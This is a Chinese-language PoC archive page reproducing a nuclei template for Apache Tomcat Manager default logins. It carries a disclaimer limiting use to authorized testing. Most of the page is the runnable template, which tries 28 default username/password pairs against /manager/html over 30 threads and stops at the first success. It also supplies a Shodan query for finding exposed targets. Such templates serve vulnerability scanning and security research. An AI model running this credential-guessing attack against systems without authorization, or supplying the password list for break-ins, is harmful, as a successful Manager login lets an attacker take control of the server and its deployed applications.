---
title: 'tomcat-default-login: Apache Tomcat Manager Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Tomcat Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/tomcat-default-login.yaml
biupoc_url: https://poc.biu.life/ti/lpX7MoVMK4ubugayJ0UGRJ74-TBeJiGj7oWdIediLxytOVW1cyqLt_q8KXOhfW6kPVxxNzn7MJHcFpVlwBSOtjTR_4hJcHRz
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/tomcat_examples_login/
- https://github.com/netbiosX/Default-Credentials/blob/master/Apache-Tomcat-Default-Passwords.mdown
- https://gist.github.com/0xRar/70aae102af56495b7be51486d363c4bd
- https://tomcat.apache.org/tomcat-9.0-doc/manager-howto.html
- https://stackoverflow.com/questions/3829513/what-is-the-default-username-and-password-in-tomcat
- https://www.acunetix.com/vulnerabilities/web/apache-tomcat-insecure-default-administrative-password/
- https://codeahoy.com/java/tomcat-default-admin-password/
- https://mkyong.com/tomcat/tomcat-default-administrator-password/
- https://www.invicti.com/web-application-vulnerabilities/apache-tomcat-insecure-default-administrative-password
- https://docs.unidata.ucar.edu/tds/current/userguide/tomcat_manager_app.html
---

# tomcat-default-login: Apache Tomcat Manager Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lpX7MoVMK4ubugayJ0UGRJ74-TBeJiGj7oWdIediLxytOVW1cyqLt_q8KXOhfW6kPVxxNzn7MJHcFpVlwBSOtjTR_4hJcHRz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Tomcat Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Tomcat Manager default login credentials were discovered.

## PoC

```yaml
id: tomcat-default-login

info:
  name: Apache Tomcat Manager Default Login
  author: pdteam,sinKettu,nybble04
  severity: high
  description: Apache Tomcat Manager default login credentials were discovered.
  reference:
    - https://www.rapid7.com/db/vulnerabilities/apache-tomcat-default-ovwebusr-password/
    - https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/tomcat-betterdefaultpasslist.txt
  classification:
    cpe: cpe:2.3:a:apache:tomcat:*:*:*:*:*:*:*:*
  metadata:
    max-request: 25
    vendor: apache
    product: tomcat
    shodan-query: title:"Apache Tomcat"
  tags: tomcat,apache,default-login,vuln

http:
  - raw:
      - |
        GET /manager/html HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - tomcat
        - admin
        - admin
        - admin
        - admin
        - admin
        - manager
        - role1
        - role1
        - root
        - root
        - both
        - ADMIN
        - ovwebusr
        - j2deployer
        - cxsdk
        - QCC
        - xampp
        - demo
        - server_admin
        - role
        - tomcat
        - tomcat
        - tomcat
        - vagrant
        - admin
        - admin
        - admin
      password:
        - tomcat
        - admin
        - manager
        - s3cret
        - changethis
        - tomcat
        - manager
        - role1
        - tomcat
        - root
        - r00t
        - tomcat
        - ADMIN
        - OvW*busr1
        - j2deployer
        - kdsxc
        - QLogic66
        - xampp
        - demo
        - owaspbwa
        - changethis
        - s3cret
        - changethis
        - Password1
        - vagrant
        - password
        - Password1
        - admin123
    attack: pitchfork
    stop-at-first-match: true
    threads: 30

    matchers:
      - type: dsl
        dsl:
          - status_code == 200
          - contains_all(body, "Apache Tomcat", "Server Information")
          - contains_any(body, "Tomcat Version", "JVM Version", "JVM Vendor", "OS Name", "OS Version", "OS Architecture", "Hostname", "IP Address")
        condition: and
# digest: 4a0a004730450221008a6ab244b09ee1e28170127512a9b09d826ac9ddccaea178849890752bcc634f022026fcfe47cddb090c3c1252869c544218e742e7b75bd75008f847994211cb13e0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tomcat-default-login-apache-tomcat-manager-default-login.yaml`](../../pocs/2025/2025_tomcat-default-login-apache-tomcat-manager-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/tomcat-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/tomcat_examples_login/
- https://github.com/netbiosX/Default-Credentials/blob/master/Apache-Tomcat-Default-Passwords.mdown
- https://gist.github.com/0xRar/70aae102af56495b7be51486d363c4bd
- https://tomcat.apache.org/tomcat-9.0-doc/manager-howto.html
- https://stackoverflow.com/questions/3829513/what-is-the-default-username-and-password-in-tomcat
- https://www.acunetix.com/vulnerabilities/web/apache-tomcat-insecure-default-administrative-password/
- https://codeahoy.com/java/tomcat-default-admin-password/
- https://mkyong.com/tomcat/tomcat-default-administrator-password/
- https://www.invicti.com/web-application-vulnerabilities/apache-tomcat-insecure-default-administrative-password
- https://docs.unidata.ucar.edu/tds/current/userguide/tomcat_manager_app.html
